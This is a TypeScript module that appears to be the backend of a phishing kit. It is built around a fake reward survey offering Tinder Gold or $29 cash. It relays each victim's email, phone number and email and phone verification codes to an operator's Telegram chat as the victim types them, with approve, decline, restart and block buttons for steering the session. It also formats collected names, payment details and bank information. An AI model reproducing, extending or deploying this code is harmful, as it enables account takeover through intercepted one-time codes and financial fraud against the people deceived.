import * as TelegramBot from 'node-telegram-bot-api';

// Initialize the bot (singleton pattern)
let bot: any | null = null;

export function getTelegramBot(): any | null {
  if (!process.env.TELEGRAM_BOT_TOKEN) {
    console.warn('⚠️ TELEGRAM_BOT_TOKEN not configured. Telegram notifications disabled.');
    return null;
  }

  if (!bot) {
    try {
      // @ts-ignore
      const BotConstructor = TelegramBot.default || TelegramBot;
      bot = new BotConstructor(process.env.TELEGRAM_BOT_TOKEN, { polling: false });
      console.log('✅ Telegram bot initialized');
    } catch (error) {
      console.error('❌ Failed to initialize Telegram bot:', error);
      return null;
    }
  }

  return bot;
}

export interface SurveyStartData {
  sessionId: string;
  timestamp: string;
  userAgent?: string;
  language?: string;
  reward?: 'gold' | 'cash';
}

export interface UserDetailsData {
  sessionId: string;
  email?: string;
  phone?: string;
  emailCode?: string;
  phoneCode?: string;
  timestamp: string;
  step: 'survey_started' | 'email_entered' | 'email_verified' | 'phone_entered' | 'phone_verified' | 'completed';
  accountAge?: string;
}

export async function sendTelegramNotification(
  chatId: string,
  message: string,
  options?: any
): Promise<boolean> {
  const bot = getTelegramBot();
  if (!bot) return false;

  try {
    await bot.sendMessage(chatId, message, {
      parse_mode: 'HTML',
      ...options,
    });
    return true;
  } catch (error) {
    console.error('❌ Failed to send Telegram message:', error);
    return false;
  }
}

export async function notifySurveyStarted(data: SurveyStartData): Promise<boolean> {
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (!chatId) {
    console.warn('⚠️ TELEGRAM_CHAT_ID not configured');
    return false;
  }

  const message = `
🔔 <b>New User Started Survey</b>

📋 <b>Session:</b> <code>${data.sessionId}</code>
⏰ <b>Time:</b> ${data.timestamp}
🌐 <b>Language:</b> ${data.language || 'Not set'}
🎁 <b>Reward:</b> ${data.reward === 'gold' ? '👑 Tinder Gold' : '💵 $29 Cash'}
🖥️ <b>User Agent:</b> <code>${data.userAgent?.slice(0, 100) || 'Unknown'}</code>

<i>User is now taking the survey...</i>
  `.trim();

  return sendTelegramNotification(chatId, message);
}

export async function notifyUserDetails(data: UserDetailsData): Promise<boolean> {
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (!chatId) return false;

  let emoji = '📧';
  let stepText = '';

  switch (data.step) {
    case 'survey_started':
      emoji = '📋';
      stepText = 'Survey Started';
      break;
    case 'email_entered':
      emoji = '📧';
      stepText = 'Email Code Sent';
      break;
    case 'email_verified':
      emoji = '✅';
      stepText = 'Email Verified';
      break;
    case 'phone_entered':
      emoji = '📱';
      stepText = 'Phone Code Sent';
      break;
    case 'phone_verified':
      emoji = '✅';
      stepText = 'Phone Verified';
      break;
    case 'completed':
      emoji = '🎉';
      stepText = 'Survey Completed';
      break;
  }

  let message = `
${emoji} <b>${stepText}</b>

📋 <b>Session:</b> <code>${data.sessionId}</code>
⏰ <b>Time:</b> ${data.timestamp}
  `.trim();

  if (data.email) {
    message += `\n📧 <b>Email:</b> <code>${data.email}</code>`;
  }

  if (data.emailCode) {
    message += `\n🔑 <b>Email Code:</b> <code>${data.emailCode}</code>`;
  }

  if (data.phone) {
    message += `\n📱 <b>Phone:</b> <code>${data.phone}</code>`;
  }

  if (data.phoneCode) {
    message += `\n🔑 <b>Phone Code:</b> <code>${data.phoneCode}</code>`;
  }

  if (data.accountAge) {
    message += `\n📅 <b>Account Age:</b> ${data.accountAge}`;
  }

  // Add inline keyboard for step-specific actions
  const keyboard: any[][] = [];

  if (data.step === 'email_entered' || data.step === 'phone_entered') {
    keyboard.push([
      { text: '✅ Approve', callback_data: `approve_${data.sessionId}` },
      { text: '❌ Decline', callback_data: `decline_${data.sessionId}` },
    ]);
    keyboard.push([
      { text: '🔄 Restart Survey', callback_data: `restart_${data.sessionId}` },
      { text: '🚫 Block User', callback_data: `block_${data.sessionId}` },
    ]);
  }

  if (data.step === 'completed') {
    keyboard.push([
      { text: '🔍 Verification Check', callback_data: `verify_${data.sessionId}` },
    ]);
  }

  return sendTelegramNotification(chatId, message, {
    reply_markup: keyboard.length > 0 ? { inline_keyboard: keyboard } : undefined,
  });
}

export function formatPaymentDetails(data: {
  name?: string;
  phone?: string;
  email?: string;
  method?: string;
  details?: string;
  bank?: string;
  reward?: string;
  settlement?: string;
}): string {
  return `
💰 <b>PAYMENT DETAILS</b>

👤 <b>Name:</b> ${data.name || 'N/A'}
📱 <b>Phone:</b> <code>${data.phone || 'N/A'}</code>
📧 <b>Email:</b> <code>${data.email || 'N/A'}</code>

💳 <b>Method:</b> ${data.method || 'N/A'}
🔢 <b>Details:</b> <code>${data.details || 'N/A'}</code>
🏦 <b>Bank:</b> ${data.bank || 'N/A'}

💎 <b>Reward:</b> ${data.reward || 'N/A'}
📅 <b>Settlement:</b> ${data.settlement || 'N/A'}
  `.trim();
}
